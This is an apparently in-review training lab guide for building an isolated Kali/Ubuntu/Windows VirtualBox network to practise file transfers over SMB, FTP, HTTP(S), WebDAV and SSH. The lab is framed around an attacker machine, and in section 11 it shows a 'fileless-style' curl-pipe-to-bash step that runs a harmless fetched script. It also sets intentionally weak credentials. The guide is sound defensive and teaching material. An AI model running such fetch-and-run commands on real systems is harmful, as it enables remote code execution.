---
id: LAB-01-GUIDE
title: LAB-01 Lab Guide
type: lab-guide
status: in-review
version: "0.9.0"
owner: course-owner
audience:
- cadre
export: exclude
last_reviewed: '2026-07-31'
tags: []
lab: LAB-01
modules:
- M02
---
# Transfer Practice Lab

> **Purpose:** Build a small, isolated file-transfer practice environment containing an Ubuntu 20.04 VM, a Windows 10 Pro VM, and a Kali Linux host. The environment supports HTTP, HTTPS, SMB, FTP, WebDAV, SSH/SCP, Raven uploads, Netcat-style transfers, OpenSSL transfers, PowerShell web methods, BITS, Certutil, WinHTTP, MSXML, `wget`, `curl`, and Bash `/dev/tcp` exercises.
>
> **Network isolation:** Use a VirtualBox **Host-only Adapter** with no default gateway and no DNS server. A temporary NAT adapter may be attached only while installing updates and packages, then removed before the final lab snapshot.
>
> **Lab credentials:** These passwords are intentionally weak because this is a disposable, isolated training environment. Do not reuse them elsewhere.

---

## 1. Lab Overview

### Network

| Item                    | Value                               |
| ----------------------- | ----------------------------------- |
| Hypervisor              | Oracle VirtualBox on Kali Linux     |
| VirtualBox network type | Host-only Adapter                   |
| Host-only interface     | `vboxnet0`                          |
| Network                 | `10.10.8.0/24`                      |
| Netmask                 | `255.255.255.0`                     |
| Default gateway         | None                                |
| DNS server              | None                                |
| DHCP                    | Disabled                            |
| Attacker machine        | Kali Linux on same isolated network |

### Systems

| System | Hostname | Operating system | Role | IPv4 address |
|---|---|---|---|---:|
| Kali host | Existing Kali hostname | Kali Linux | VirtualBox host, transfer server, packet capture and validation | `10.10.8.30/24` on `vboxnet0` |
| Ubuntu VM | `ubu-ws` | Ubuntu 20.04 | Linux transfer target and server | `10.10.8.10/24` |
| Windows VM | `WINDOWS-TRANSFER` | Windows 10 Pro | Windows transfer target and server | `10.10.8.20/24` |

### Credentials

| System or temporary service | Username | Password | Notes |
|---|---|---|---|
| Ubuntu VM | `ubuntu` | `ubuntu` | Local administrator through `sudo` |
| Windows VM | `windows` | `windows` | Local Administrator |
| Temporary Kali SMB/FTP services | `ubuntu` | `ubuntu` | Service credentials only; not a Kali OS account |
| Kali SSH/SCP | Existing Kali username | Existing Kali password | Used only when testing SCP directly to the host |

### Intended Transfer Paths

```text
Kali host 10.10.8.30
    ↕ HTTP / HTTPS / SMB / FTP / WebDAV / SSH / SCP / Raven / OpenSSL
Ubuntu 20.04 10.10.8.10
    ↕ HTTP / HTTPS / SMB / FTP / WebDAV / SSH / SCP
Windows 10 Pro 10.10.8.20
```

### Core Service Matrix

| Service or technique | Kali host | Ubuntu VM | Windows VM |
|---|---|---|---|
| HTTP server | Python | Apache | IIS |
| HTTPS server | Raven behind Stunnel / OpenSSL | Apache SSL | IIS HTTPS |
| SMB server | Impacket SMB server | Samba | Windows File Sharing |
| FTP server | `pyftpdlib` | `vsftpd` | IIS FTP |
| WebDAV server | WsgiDAV | Apache WebDAV | IIS WebDAV |
| SSH/SCP server | Optional OpenSSH | OpenSSH | Windows OpenSSH Server |
| Web upload receiver | Raven | Client | Client |
| Windows native web clients | N/A | N/A | PowerShell, BITS, Certutil, WinHTTP, MSXML |
| Linux native web clients | `wget`, `curl`, Bash | `wget`, `curl`, Bash | Optional `curl.exe` |

> Services on the same host must not bind to the same TCP port simultaneously. The port plan in this guide avoids most conflicts, but stop a previous test listener if a new service reports that its port is already in use.

---

## 2. VirtualBox Host-only Network Configuration

### Create the Host-only Network in the VirtualBox GUI

On Kali, open VirtualBox and go to one of the following paths, depending on the installed version:

```text
File
> Tools
> Network Manager
> Host-only Networks
```

or:

```text
File
> Host Network Manager
```

Create or edit the host-only adapter:

```text
Name:              vboxnet0
IPv4 address:      10.10.8.30
IPv4 network mask: 255.255.255.0
IPv6:              Disabled, if not required
DHCP server:       Disabled
```

The Kali host receives `10.10.8.30/24` directly on `vboxnet0`.

### Optional VirtualBox CLI Configuration

If preferred, configure the interface from Kali:

```bash
VBoxManage hostonlyif ipconfig vboxnet0 \
  --ip 10.10.8.30 \
  --netmask 255.255.255.0
```

Verify:

```bash
ip addr show vboxnet0
ip route | grep 10.10.8.0
```

Expected route:

```text
10.10.8.0/24 dev vboxnet0 proto kernel scope link src 10.10.8.30
```

If the interface exists but is down:

```bash
sudo ip link set vboxnet0 up
```

### Attach the Ubuntu VM

Power off the Ubuntu VM and open:

```text
Ubuntu VM
> Settings
> Network
> Adapter 1
```

Configure:

```text
Enable Network Adapter: Enabled
Attached to:            Host-only Adapter
Name:                   vboxnet0
Adapter Type:           Intel PRO/1000 MT Desktop
Promiscuous Mode:       Deny
Cable Connected:        Enabled
```

### Attach the Windows VM

Power off the Windows VM and open:

```text
Windows VM
> Settings
> Network
> Adapter 1
```

Configure:

```text
Enable Network Adapter: Enabled
Attached to:            Host-only Adapter
Name:                   vboxnet0
Adapter Type:           Intel PRO/1000 MT Desktop
Promiscuous Mode:       Deny
Cable Connected:        Enabled
```

### Temporary Internet Access for Installation

If Ubuntu or Windows requires package installation or updates:

1. Add **Adapter 2** as `NAT`.
2. Complete package installation and Windows cumulative updates.
3. Shut down the VM.
4. Disable or remove Adapter 2.
5. Confirm only the host-only adapter remains enabled.

Do not configure a gateway on the host-only adapter.

---

# Part I — Ubuntu 20.04 VM

## 3. Install and Prepare Ubuntu

Install Ubuntu 20.04 and create the account:

```text
Username: ubuntu
Password: ubuntu
```

Install VirtualBox Guest Additions if desired, then continue with static networking and service configuration.

## 4. Configure the Ubuntu Hostname

Set the hostname:

```bash
sudo hostnamectl set-hostname ubu-ws
```

Verify:

```bash
hostnamectl
hostname
```

Expected hostname:

```text
ubu-ws
```

## 5. Configure the Ubuntu Static Address with Netplan

First verify the VirtualBox interface name:

```bash
ip link
```

This guide assumes:

```text
enp0s3
```

Use Netplan. Create a dedicated configuration file:

```bash
sudo nano /etc/netplan/99-static-enp0s3.yaml
```

Insert:

```yaml
network:
  version: 2
  ethernets:
    enp0s3:
      dhcp4: false
      dhcp6: false
      addresses:
        - 10.10.8.10/24
```

No `routes` or `nameservers` sections are required because the host-only adapter must not use a gateway or DNS server. Netplan configurations stored under `/etc/netplan/` persist across reboots.

### Check for Conflicting Netplan Files

List and inspect the existing configuration:

```bash
ls -la /etc/netplan/
sudo grep -R . /etc/netplan/
```

Ensure another YAML file does not configure `enp0s3` with DHCP or a different static address. If an older file configures the same interface, remove that interface section or disable the file by renaming it, for example:

```bash
sudo mv /etc/netplan/00-installer-config.yaml \
  /etc/netplan/00-installer-config.yaml.disabled
```

Only disable a file after confirming it conflicts with the new `enp0s3` definition.

### Set Secure Permissions and Validate

```bash
sudo chmod 600 /etc/netplan/99-static-enp0s3.yaml
sudo netplan generate
sudo netplan try
```

Confirm the configuration when prompted. After confirming connectivity, apply it permanently:

```bash
sudo netplan apply
sudo reboot now
```

### Verify After Reboot

```bash
ip a
ip addr show enp0s3
ip route
```

Expected address:

```text
inet 10.10.8.10/24
```

Expected route:

```text
10.10.8.0/24 dev enp0s3 proto kernel scope link src 10.10.8.10
```

There should be no default route through `enp0s3`.

## 6. Configure Ubuntu Host Resolution

Edit:

```bash
sudo nano /etc/hosts
```

Use a suitable local section:

```text
127.0.0.1       localhost
127.0.1.1       ubu-ws

10.10.8.10      ubu-ws
10.10.8.20      WINDOWS-TRANSFER
```

Verify:

```bash
getent hosts ubu-ws
getent hosts WINDOWS-TRANSFER
ping -c 4 10.10.8.30
ping -c 4 WINDOWS-TRANSFER
```

## 7. Install Ubuntu Packages

While temporary NAT access is available, run:

```bash
sudo apt update
sudo apt install -y \
  openssh-server \
  openssh-client \
  samba \
  smbclient \
  vsftpd \
  apache2 \
  apache2-utils \
  curl \
  wget \
  ftp \
  netcat-openbsd \
  openssl \
  php-cli \
  python3 \
  python3-pip \
  ufw
```

After installation, remove the temporary NAT adapter and continue on the isolated host-only network.

---

## 8. Configure Ubuntu SSH and SCP

Enable and start OpenSSH:

```bash
sudo systemctl enable --now ssh
```

Verify:

```bash
sudo systemctl status ssh --no-pager
sudo ss -lntp | grep ':22'
```

Expected listener:

```text
0.0.0.0:22
```

Test from Kali:

```bash
ssh ubuntu@10.10.8.10
```

Password:

```text
ubuntu
```

Test upload from Kali to Ubuntu:

```bash
echo "Kali to Ubuntu through SCP" > /tmp/scp-test.txt
scp /tmp/scp-test.txt ubuntu@10.10.8.10:/home/ubuntu/
```

Test download from Ubuntu to Kali:

```bash
scp ubuntu@10.10.8.10:/etc/hostname .
```

---

## 9. Configure Ubuntu SMB with Samba

Create the share directory:

```bash
sudo mkdir -p /srv/samba/transfer
sudo chown ubuntu:ubuntu /srv/samba/transfer
sudo chmod 0775 /srv/samba/transfer
```

Create a harmless test file:

```bash
echo "Ubuntu SMB test file" | \
  sudo tee /srv/samba/transfer/ubuntu-smb.txt
sudo chown ubuntu:ubuntu /srv/samba/transfer/ubuntu-smb.txt
```

Back up the Samba configuration:

```bash
sudo cp /etc/samba/smb.conf /etc/samba/smb.conf.backup
```

Edit:

```bash
sudo nano /etc/samba/smb.conf
```

Add at the end:

```ini
[transfer]
   comment = File Transfer Lab
   path = /srv/samba/transfer
   browseable = yes
   read only = no
   writable = yes
   guest ok = no
   valid users = ubuntu
   create mask = 0664
   directory mask = 0775
```

Set the Samba password:

```bash
sudo smbpasswd -a ubuntu
sudo smbpasswd -e ubuntu
```

Enter:

```text
ubuntu
```

Validate and restart:

```bash
testparm
sudo systemctl enable --now smbd
sudo systemctl restart smbd
```

Verify:

```bash
sudo ss -lntp | grep -E ':139|:445'
```

Test from Kali:

```bash
smbclient -L //10.10.8.10 -U ubuntu
smbclient //10.10.8.10/transfer -U ubuntu
```

Inside `smbclient`:

```text
ls
get ubuntu-smb.txt
put /etc/hostname kali-hostname.txt
exit
```

---

## 10. Configure Ubuntu FTP with `vsftpd`

Back up the configuration:

```bash
sudo cp /etc/vsftpd.conf /etc/vsftpd.conf.backup
```

Edit:

```bash
sudo nano /etc/vsftpd.conf
```

Ensure the following values are present only once:

```ini
listen=YES
listen_ipv6=NO
anonymous_enable=NO
local_enable=YES
write_enable=YES
local_umask=022
use_localtime=YES
xferlog_enable=YES
connect_from_port_20=YES
chroot_local_user=YES
allow_writeable_chroot=YES
local_root=/home/ubuntu/ftp

pasv_enable=YES
pasv_min_port=40000
pasv_max_port=40100
pasv_address=10.10.8.10
```

Create the FTP directory and test file:

```bash
mkdir -p /home/ubuntu/ftp
echo "Ubuntu FTP test file" > /home/ubuntu/ftp/ubuntu-ftp.txt
chmod 0755 /home/ubuntu/ftp
```

Enable and restart:

```bash
sudo systemctl enable --now vsftpd
sudo systemctl restart vsftpd
```

Verify:

```bash
sudo systemctl status vsftpd --no-pager
sudo ss -lntp | grep ':21'
```

Test from Kali:

```bash
ftp 10.10.8.10
```

Credentials:

```text
ubuntu
ubuntu
```

Inside FTP:

```text
binary
ls
get ubuntu-ftp.txt
put /etc/hostname kali-hostname.txt
bye
```

---

## 11. Configure Ubuntu HTTP with Apache

Create a transfer directory:

```bash
sudo mkdir -p /var/www/html/files
sudo chown -R ubuntu:www-data /var/www/html/files
sudo chmod -R 0775 /var/www/html/files
```

Create test content:

```bash
echo "Ubuntu HTTP transfer test" | \
  sudo tee /var/www/html/files/ubuntu-http.txt
```

Create a harmless Bash script:

```bash
cat <<'SCRIPT' | sudo tee /var/www/html/files/test-transfer.sh
#!/bin/bash
echo "Ubuntu HTTP script executed successfully"
hostname
whoami
SCRIPT
```

Enable Apache:

```bash
sudo systemctl enable --now apache2
```

Verify locally:

```bash
curl http://127.0.0.1/files/ubuntu-http.txt
sudo ss -lntp | grep ':80'
```

Test from Kali:

```bash
wget http://10.10.8.10/files/ubuntu-http.txt
curl -o /tmp/ubuntu-http.txt \
  http://10.10.8.10/files/ubuntu-http.txt
```

Fileless-style execution of the harmless script:

```bash
curl http://10.10.8.10/files/test-transfer.sh | bash
```

---

## 12. Configure Ubuntu HTTPS with Apache

Enable the SSL module:

```bash
sudo a2enmod ssl
sudo mkdir -p /etc/apache2/lab-cert
```

Create a self-signed certificate:

```bash
sudo openssl req \
  -x509 \
  -nodes \
  -newkey rsa:2048 \
  -sha256 \
  -days 365 \
  -keyout /etc/apache2/lab-cert/ubu-ws.key \
  -out /etc/apache2/lab-cert/ubu-ws.crt \
  -subj "/CN=ubu-ws" \
  -addext "subjectAltName=DNS:ubu-ws,IP:10.10.8.10"
```

Edit:

```bash
sudo nano /etc/apache2/sites-available/default-ssl.conf
```

Set:

```apache
SSLCertificateFile /etc/apache2/lab-cert/ubu-ws.crt
SSLCertificateKeyFile /etc/apache2/lab-cert/ubu-ws.key
```

Enable and restart:

```bash
sudo a2ensite default-ssl
sudo apache2ctl configtest
sudo systemctl restart apache2
```

Verify:

```bash
sudo ss -lntp | grep ':443'
curl -k https://10.10.8.10/files/ubuntu-http.txt
```

The `-k` option is used because the lab certificate is self-signed.

---

## 13. Configure Ubuntu WebDAV with Apache

Enable the required modules:

```bash
sudo a2enmod dav
sudo a2enmod dav_fs
```

Create the WebDAV directory:

```bash
sudo mkdir -p /var/www/webdav
sudo chown -R www-data:www-data /var/www/webdav
sudo chmod -R 0775 /var/www/webdav
```

Create credentials:

```bash
sudo htpasswd -c /etc/apache2/webdav.password ubuntu
```

Enter:

```text
ubuntu
```

Create the configuration:

```bash
sudo nano /etc/apache2/conf-available/webdav.conf
```

Insert:

```apache
DavLockDB /var/lock/apache2/DavLock

Alias /webdav/ /var/www/webdav/

<Directory /var/www/webdav/>
    DAV On
    Options Indexes

    AuthType Basic
    AuthName "Ubuntu WebDAV Lab"
    AuthUserFile /etc/apache2/webdav.password
    Require valid-user
</Directory>
```

Enable and restart:

```bash
sudo a2enconf webdav
sudo apache2ctl configtest
sudo systemctl restart apache2
```

Create a test file:

```bash
echo "Ubuntu WebDAV test" | \
  sudo tee /var/www/webdav/webdav-test.txt
sudo chown www-data:www-data /var/www/webdav/webdav-test.txt
```

### Correct WebDAV Test Commands

Use the trailing slash when listing the WebDAV root:

```bash
curl -u ubuntu:ubuntu -fL \
  http://10.10.8.10/webdav/
```

Download from the **WebDAV alias path**, not from the Apache document root:

```bash
curl -u ubuntu:ubuntu \
  --fail \
  --show-error \
  --location \
  --output webdav-test.txt \
  http://10.10.8.10/webdav/webdav-test.txt
```

Verify:

```bash
cat webdav-test.txt
```

Expected:

```text
Ubuntu WebDAV test
```

Upload from Kali:

```bash
echo "Uploaded from Kali" > kali-webdav-upload.txt

curl -u ubuntu:ubuntu \
  --fail \
  --show-error \
  --upload-file kali-webdav-upload.txt \
  http://10.10.8.10/webdav/kali-webdav-upload.txt
```

Confirm:

```bash
curl -u ubuntu:ubuntu \
  --fail \
  --show-error \
  http://10.10.8.10/webdav/kali-webdav-upload.txt
```

Verify on Ubuntu:

```bash
ls -la /var/www/webdav/
```

### Known WebDAV URL Error

This request:

```text
http://10.10.8.10/webdav
```

normally receives an HTTP `301` redirect to:

```text
http://10.10.8.10/webdav/
```

This incorrect download URL:

```text
http://10.10.8.10/webdav-test.txt
```

requests the Apache document root and returns `404 Not Found`.

The correct URL is:

```text
http://10.10.8.10/webdav/webdav-test.txt
```

Always use `curl --fail` when downloading test files so an HTML error response is not silently saved under the requested filename.

---

## 14. Configure the Ubuntu Firewall

Use UFW with rules restricted to the host-only subnet:

```bash
sudo ufw default deny incoming
sudo ufw default allow outgoing

sudo ufw allow from 10.10.8.0/24 to any port 21 proto tcp
sudo ufw allow from 10.10.8.0/24 to any port 22 proto tcp
sudo ufw allow from 10.10.8.0/24 to any port 80 proto tcp
sudo ufw allow from 10.10.8.0/24 to any port 139 proto tcp
sudo ufw allow from 10.10.8.0/24 to any port 443 proto tcp
sudo ufw allow from 10.10.8.0/24 to any port 445 proto tcp
sudo ufw allow from 10.10.8.0/24 to any port 40000:40100 proto tcp

sudo ufw enable
sudo ufw status numbered
```

Do not disable the firewall globally. Keep rules scoped to `10.10.8.0/24`.

---

# Part II — Windows 10 Pro VM

## 15. Install and Prepare Windows

Install Windows 10 Pro and create:

```text
Username: windows
Password: windows
Account type: Local Administrator
```

Install VirtualBox Guest Additions.

## 16. Rename the Windows Computer

Open:

```text
Settings
> System
> About
> Rename this PC
```

Set:

```text
WINDOWS-TRANSFER
```

Restart Windows.

Verify in Command Prompt:

```cmd
hostname
```

Expected:

```text
WINDOWS-TRANSFER
```

## 17. Configure the Windows Static Address

Open:

```text
Control Panel
> Network and Internet
> Network and Sharing Center
> Change adapter settings
```

Right-click the VirtualBox Ethernet adapter:

```text
Ethernet
> Properties
```

Select:

```text
Internet Protocol Version 4 (TCP/IPv4)
> Properties
```

Configure:

```text
IP address:       10.10.8.20
Subnet mask:      255.255.255.0
Default gateway:  blank
Preferred DNS:    blank
Alternate DNS:    blank
```

Verify:

```cmd
ipconfig /all
```

Test Kali and Ubuntu by IP:

```cmd
ping 10.10.8.30
ping 10.10.8.10
```

## 18. Set the Windows Network Profile

Host-only networks may appear as an unidentified public network. Open PowerShell as Administrator:

```powershell
Get-NetConnectionProfile
```

Identify the correct interface alias, then set it to Private:

```powershell
Set-NetConnectionProfile `
  -InterfaceAlias "Ethernet" `
  -NetworkCategory Private
```

Verify:

```powershell
Get-NetConnectionProfile
```

## 19. Configure the Windows Hosts File

Open Notepad as Administrator and edit:

```text
C:\Windows\System32\drivers\etc\hosts
```

Add:

```text
10.10.8.10    ubu-ws
10.10.8.20    WINDOWS-TRANSFER
```

Flush cached resolution:

```cmd
ipconfig /flushdns
```

Test:

```cmd
ping ubu-ws
ping WINDOWS-TRANSFER
```

## 20. Add the Required ICMPv4 Firewall Rule

Open PowerShell as Administrator and run:

```powershell
New-NetFirewallRule `
  -DisplayName "Allow ICMPv4 from 10.10.8.0-24" `
  -Direction Inbound `
  -Protocol ICMPv4 `
  -IcmpType 8 `
  -RemoteAddress 10.10.8.0/24 `
  -Action Allow `
  -Profile Any
```

Verify:

```powershell
Get-NetFirewallRule `
  -DisplayName "Allow ICMPv4 from 10.10.8.0-24"
```

This rule allows inbound ICMP echo requests from the isolated lab subnet regardless of whether Windows classifies the host-only network as Private, Public, or Domain.

---

## 21. Configure Windows Firewall Rules for Lab Services

Windows features may create built-in firewall rules automatically, but create explicit subnet-scoped rules to make the lab predictable.

Run PowerShell as Administrator:

```powershell
$Subnet = "10.10.8.0/24"

New-NetFirewallRule `
  -DisplayName "Lab - FTP Control TCP 21" `
  -Direction Inbound `
  -Protocol TCP `
  -LocalPort 21 `
  -RemoteAddress $Subnet `
  -Action Allow `
  -Profile Any

New-NetFirewallRule `
  -DisplayName "Lab - SSH TCP 22" `
  -Direction Inbound `
  -Protocol TCP `
  -LocalPort 22 `
  -RemoteAddress $Subnet `
  -Action Allow `
  -Profile Any

New-NetFirewallRule `
  -DisplayName "Lab - HTTP TCP 80" `
  -Direction Inbound `
  -Protocol TCP `
  -LocalPort 80 `
  -RemoteAddress $Subnet `
  -Action Allow `
  -Profile Any

New-NetFirewallRule `
  -DisplayName "Lab - NetBIOS Session TCP 139" `
  -Direction Inbound `
  -Protocol TCP `
  -LocalPort 139 `
  -RemoteAddress $Subnet `
  -Action Allow `
  -Profile Any

New-NetFirewallRule `
  -DisplayName "Lab - HTTPS TCP 443" `
  -Direction Inbound `
  -Protocol TCP `
  -LocalPort 443 `
  -RemoteAddress $Subnet `
  -Action Allow `
  -Profile Any

New-NetFirewallRule `
  -DisplayName "Lab - SMB TCP 445" `
  -Direction Inbound `
  -Protocol TCP `
  -LocalPort 445 `
  -RemoteAddress $Subnet `
  -Action Allow `
  -Profile Any

New-NetFirewallRule `
  -DisplayName "Lab - WebDAV TCP 8080" `
  -Direction Inbound `
  -Protocol TCP `
  -LocalPort 8080 `
  -RemoteAddress $Subnet `
  -Action Allow `
  -Profile Any

New-NetFirewallRule `
  -DisplayName "Lab - FTP Passive TCP 40000-40100" `
  -Direction Inbound `
  -Protocol TCP `
  -LocalPort 40000-40100 `
  -RemoteAddress $Subnet `
  -Action Allow `
  -Profile Any
```

If a rule already exists with the same display name, remove the duplicate or skip its creation.

Review the lab rules:

```powershell
Get-NetFirewallRule |
  Where-Object DisplayName -Like "Lab -*" |
  Select-Object DisplayName, Enabled, Profile, Direction, Action
```

---

## 22. Configure Windows SMB File Sharing

### Enable Sharing Features

Open:

```text
Control Panel
> Network and Internet
> Network and Sharing Center
> Change advanced sharing settings
```

Under **Private**, enable:

```text
Turn on network discovery
Turn on file and printer sharing
```

Under **All Networks**, enable:

```text
Turn on password protected sharing
```

Do not enable SMB 1.0. Windows 10 uses SMB 2 and SMB 3 by default.

### Create the Share

Create:

```text
C:\TransferLab\SMB
```

Create a test file:

```text
C:\TransferLab\SMB\windows-smb.txt
```

Suggested contents:

```text
Windows SMB transfer test
```

Right-click `C:\TransferLab\SMB`:

```text
Properties
> Sharing
> Advanced Sharing
```

Configure:

```text
Share this folder: enabled
Share name:         transfer
```

Open **Permissions** and grant the local `windows` account:

```text
Full Control
Change
Read
```

For a simple disposable lab, `Everyone` may also receive Full Control, but password-protected sharing should remain enabled.

Open the **Security** tab and ensure `WINDOWS-TRANSFER\windows` has NTFS **Modify** or **Full Control**.

### Test from Kali

```bash
smbclient //10.10.8.20/transfer -U windows
```

Password:

```text
windows
```

Inside:

```text
ls
get windows-smb.txt
put /etc/hostname kali-hostname.txt
exit
```

### Test from Ubuntu

```bash
smbclient //10.10.8.20/transfer -U windows
```

---

## 23. Install Windows OpenSSH Client and Server

Open:

```text
Settings
> Apps
> Optional features
> Add a feature
```

Install:

```text
OpenSSH Client
OpenSSH Server
```

After installation, apply or reapply the cumulative update available for the Windows 10 installation. Windows 10 OpenSSH can fail when the OpenSSH files and `%ProgramData%\ssh` permissions are inconsistent.

The required operational sequence is:

```text
Install OpenSSH Client and Server
→ Reapply the cumulative update
→ Correct OpenSSH folder ACLs
→ Set private host-key ownership to SYSTEM
→ Validate sshd
→ Start and enable the service
```

## 24. Repair Windows OpenSSH Server

Open PowerShell as Administrator and run the complete repair block:

```powershell
# Run as Administrator

Stop-Service sshd -ErrorAction SilentlyContinue

$sshPath       = "$env:ProgramData\ssh"
$logsPath      = "$sshPath\logs"
$sshd          = "$env:WINDIR\System32\OpenSSH\sshd.exe"
$systemAccount = New-Object System.Security.Principal.NTAccount(
    "NT AUTHORITY\SYSTEM"
)

New-Item -ItemType Directory -Path $sshPath -Force | Out-Null
New-Item -ItemType Directory -Path $logsPath -Force | Out-Null

& "$env:WINDIR\System32\OpenSSH\ssh-keygen.exe" -A

# Folder ACL
$folderAcl = New-Object System.Security.AccessControl.DirectorySecurity
$folderAcl.SetAccessRuleProtection($true, $false)

$folderAcl.AddAccessRule(
    (New-Object System.Security.AccessControl.FileSystemAccessRule(
        "NT AUTHORITY\SYSTEM",
        "FullControl",
        "ContainerInherit,ObjectInherit",
        "None",
        "Allow"
    ))
)

$folderAcl.AddAccessRule(
    (New-Object System.Security.AccessControl.FileSystemAccessRule(
        "BUILTIN\Administrators",
        "FullControl",
        "ContainerInherit,ObjectInherit",
        "None",
        "Allow"
    ))
)

$folderAcl.AddAccessRule(
    (New-Object System.Security.AccessControl.FileSystemAccessRule(
        "NT AUTHORITY\Authenticated Users",
        "ReadAndExecute",
        "ContainerInherit,ObjectInherit",
        "None",
        "Allow"
    ))
)

Set-Acl -Path $sshPath -AclObject $folderAcl
Set-Acl -Path $logsPath -AclObject $folderAcl

# Private host-key ACL and owner
Get-ChildItem "$sshPath\ssh_host_*_key" |
    Where-Object Name -NotLike "*.pub" |
    ForEach-Object {
        $keyAcl = New-Object System.Security.AccessControl.FileSecurity
        $keyAcl.SetAccessRuleProtection($true, $false)
        $keyAcl.SetOwner($systemAccount)

        $keyAcl.AddAccessRule(
            (New-Object System.Security.AccessControl.FileSystemAccessRule(
                "NT AUTHORITY\SYSTEM",
                "FullControl",
                "Allow"
            ))
        )

        $keyAcl.AddAccessRule(
            (New-Object System.Security.AccessControl.FileSystemAccessRule(
                "BUILTIN\Administrators",
                "FullControl",
                "Allow"
            ))
        )

        Set-Acl -Path $_.FullName -AclObject $keyAcl
    }

# Validate
& $sshd -t

if ($LASTEXITCODE -ne 0) {
    throw "sshd configuration validation failed."
}

Start-Service sshd
Set-Service sshd -StartupType Automatic

if (-not (Get-NetFirewallRule `
        -Name "OpenSSH-Server-In-TCP" `
        -ErrorAction SilentlyContinue)) {

    New-NetFirewallRule `
        -Name "OpenSSH-Server-In-TCP" `
        -DisplayName "OpenSSH Server (sshd)" `
        -Enabled True `
        -Direction Inbound `
        -Protocol TCP `
        -Action Allow `
        -LocalPort 22
}

Get-Service sshd
Get-NetTCPConnection -LocalPort 22 -State Listen
Test-NetConnection localhost -Port 22
```

Expected results:

```text
sshd service: Running
TCP/22:        Listen
TcpTestSucceeded: True
```

Test from Kali:

```bash
ssh windows@10.10.8.20
```

Password:

```text
windows
```

Test SCP upload:

```bash
scp /etc/hostname \
  windows@10.10.8.20:C:/Users/windows/Desktop/kali-hostname.txt
```

Test SCP download:

```bash
scp windows@10.10.8.20:C:/Windows/win.ini .
```

### OpenSSH Diagnostic Mode

If the service still fails, stop it and run the daemon interactively:

```powershell
Stop-Service sshd -ErrorAction SilentlyContinue
& "$env:WINDIR\System32\OpenSSH\sshd.exe" -ddd
```

Use diagnostic mode only for troubleshooting. Restart the service afterward.

---

## 25. Enable IIS Components

Open:

```text
Control Panel
> Programs
> Programs and Features
> Turn Windows features on or off
```

Enable:

```text
Internet Information Services
```

Under **Web Management Tools**, enable:

```text
IIS Management Console
```

Under **World Wide Web Services > Common HTTP Features**, enable:

```text
Default Document
Directory Browsing
HTTP Errors
Static Content
WebDAV Publishing
```

Under **World Wide Web Services > Security**, enable:

```text
Basic Authentication
Windows Authentication
```

Under **Internet Information Services > FTP Server**, enable:

```text
FTP Service
FTP Extensibility
```

Complete the feature installation.

---

## 26. Configure Windows IIS HTTP

Create:

```text
C:\TransferLab\HTTP
```

Create:

```text
C:\TransferLab\HTTP\windows-http.txt
```

Suggested contents:

```text
Windows IIS HTTP transfer test
```

Open:

```text
Internet Information Services (IIS) Manager
```

The built-in **Default Web Site** normally owns the wildcard binding `*:80`. Stop it before creating the dedicated site:

```text
Sites
> Default Web Site
> Stop
```

Alternatively, repurpose the Default Web Site instead of creating a second site. Do not leave two sites competing for the same IP/port binding.

Right-click **Sites** and select **Add Website**:

```text
Site name:                WindowsTransferHTTP
Physical path:            C:\TransferLab\HTTP
Type:                     http
IP address:               10.10.8.20
Port:                     80
Host name:                blank
Start Website immediately: enabled
```

Select the site and enable:

```text
Directory Browsing
```

Ensure `IIS_IUSRS` has Read and Execute permission on `C:\TransferLab\HTTP`.

Test from Kali:

```bash
curl --fail http://10.10.8.20/windows-http.txt
```

Test from Ubuntu:

```bash
wget http://10.10.8.20/windows-http.txt
```

---

## 27. Configure Windows IIS HTTPS

In IIS Manager, select the server node:

```text
WINDOWS-TRANSFER
```

Open:

```text
Server Certificates
> Create Self-Signed Certificate
```

Configure:

```text
Friendly name: WindowsTransferLab
Certificate store: Personal
```

Select the `WindowsTransferHTTP` site:

```text
Bindings
> Add
```

Configure:

```text
Type:            https
IP address:      10.10.8.20
Port:            443
Host name:       blank
SSL certificate: WindowsTransferLab
```

Test from Kali:

```bash
curl -k --fail https://10.10.8.20/windows-http.txt
```

Test from Ubuntu:

```bash
wget --no-check-certificate \
  https://10.10.8.20/windows-http.txt
```

---

## 28. Configure Windows IIS FTP

Create:

```text
C:\TransferLab\FTP
```

Create:

```text
C:\TransferLab\FTP\windows-ftp.txt
```

Grant `WINDOWS-TRANSFER\windows` NTFS Modify permission on the folder.

In IIS Manager, right-click **Sites** and select **Add FTP Site**:

```text
FTP site name: WindowsTransferFTP
Physical path: C:\TransferLab\FTP
```

Binding and SSL:

```text
IP address: 10.10.8.20
Port:       21
SSL:        No SSL
Start automatically: enabled
```

Authentication and authorization:

```text
Authentication: Basic enabled, Anonymous disabled
Allow access to: Specified users
User:            windows
Permissions:     Read and Write
```

### Configure FTP Passive Ports

Select the IIS server node and open:

```text
FTP Firewall Support
```

Set:

```text
Data Channel Port Range: 40000-40100
External IP Address:     blank
```

No external address is required because the lab has no NAT.

Apply the setting and restart IIS/FTP:

```powershell
iisreset
Restart-Service ftpsvc -ErrorAction SilentlyContinue
```

Test from Kali:

```bash
ftp 10.10.8.20
```

Credentials:

```text
windows
windows
```

Inside:

```text
binary
ls
get windows-ftp.txt
put /etc/hostname kali-hostname.txt
bye
```

---

## 29. Configure Windows IIS WebDAV

Create:

```text
C:\TransferLab\WebDAV
```

Grant `WINDOWS-TRANSFER\windows` NTFS Modify permission on the folder.

In IIS Manager, add a new website:

```text
Site name:     WindowsTransferWebDAV
Physical path: C:\TransferLab\WebDAV
Type:          http
IP address:    10.10.8.20
Port:          8080
Host name:     blank
```

Select the new site and open:

```text
WebDAV Authoring Rules
```

Select:

```text
Enable WebDAV
```

Add an authoring rule:

```text
Allow access to: Specified users
User:            windows
Permissions:     Read, Source, Write
```

Open **Authentication**:

```text
Anonymous Authentication: Disabled
Basic Authentication:     Enabled
```

Open **Directory Browsing** and enable it.

Open **Authorization Rules** and add:

```text
Allow
Specified user: windows
```

Test from Kali:

```bash
curl -u windows:windows --fail \
  http://10.10.8.20:8080/
```

Upload:

```bash
curl -u windows:windows \
  --fail \
  --upload-file /etc/hostname \
  http://10.10.8.20:8080/kali-hostname.txt
```

Download:

```bash
curl -u windows:windows \
  --fail \
  --output downloaded-hostname.txt \
  http://10.10.8.20:8080/kali-hostname.txt
```

---

## 30. Enable the Windows WebClient Service

Windows uses the WebClient service for WebDAV UNC paths such as:

```text
\\10.10.8.30@80\DavWWWRoot
```

Open:

```text
Services
> WebClient
```

Configure:

```text
Startup type: Automatic
Service status: Start
```

PowerShell equivalent:

```powershell
Set-Service WebClient -StartupType Automatic
Start-Service WebClient
Get-Service WebClient
```

